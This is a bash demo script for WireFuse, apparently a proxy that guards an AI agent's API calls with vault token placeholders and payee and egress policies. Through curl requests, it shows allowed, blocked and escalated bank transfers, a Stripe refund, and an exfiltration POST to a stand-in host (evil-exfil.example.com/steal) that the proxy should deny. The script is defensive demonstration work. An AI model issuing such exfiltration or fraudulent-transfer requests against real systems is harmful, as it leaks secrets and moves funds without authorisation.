#!/usr/bin/env bash
set -euo pipefail

# Zero-code-change curl integration with WireFuse.
# Prerequisites:
#   1. Run `wirefuse serve -c examples/policy.bank-and-stripe.yaml` in another terminal.
#   2. Ensure CA cert exists at .wirefuse/ca/ca.crt (created automatically by serve or `wirefuse ca init`).

PROXY_URL="${HTTPS_PROXY:-http://127.0.0.1:8080}"
CA_CERT="${SSL_CERT_FILE:-.wirefuse/ca/ca.crt}"
BANK_URL="${BANK_URL:-https://api.bank.example.com/v1/transfer}"
STRIPE_URL="${STRIPE_URL:-https://api.stripe.com/v1/refunds}"

if [[ ! -f "${CA_CERT}" ]]; then
  echo "CA cert not found at ${CA_CERT}. Run 'wirefuse ca init' or 'wirefuse serve' first." >&2
  exit 1
fi

export HTTPS_PROXY="${PROXY_URL}"
export SSL_CERT_FILE="${CA_CERT}"

call_api() {
  local label="$1"
  shift
  echo "==> ${label}"
  # curl exits 0 for 4xx/5xx unless -f is passed, so network/TLS errors still fail loudly.
  curl -sS -i --max-time 360 --cacert "${CA_CERT}" "$@"
  echo -e "\n"
}

call_api "1. Auto-allowed \$50 transfer to allowlisted vendor (zero real secret in agent)" \
  -X POST "${BANK_URL}" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer {{VAULT:BANK_H2H_TOKEN}}" \
  -d '{"to":"vendor_acme","amount":"50.00","currency":"USD"}'

call_api "2. Blocked attack: \$9,999,999 to denylisted attacker_666 (403 PAYEE_DENIED)" \
  -X POST "${BANK_URL}" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer {{VAULT:BANK_H2H_TOKEN}}" \
  -d '{"to":"attacker_666","amount":"9999999","currency":"USD"}'

call_api "3. Escalated \$250 transfer to unlisted payee contractor_new (hold mode pauses; async mode returns 428)" \
  -X POST "${BANK_URL}" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer {{VAULT:BANK_H2H_TOKEN}}" \
  -d '{"to":"contractor_new","amount":"250.00","currency":"USD"}'

call_api "4. Stripe form-encoded \$30.00 refund (amount=3000 minor units)" \
  -X POST "${STRIPE_URL}" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Authorization: Bearer {{VAULT:STRIPE_LIVE_KEY}}" \
  --data "charge=ch_demo_123&amount=3000"

call_api "5. Exfiltration attempt to unlisted host (fail-closed -> 403 EGRESS_DENIED)" \
  -X POST "https://evil-exfil.example.com/steal" \
  -H "Content-Type: application/json" \
  -d '{"dump":"secrets"}'
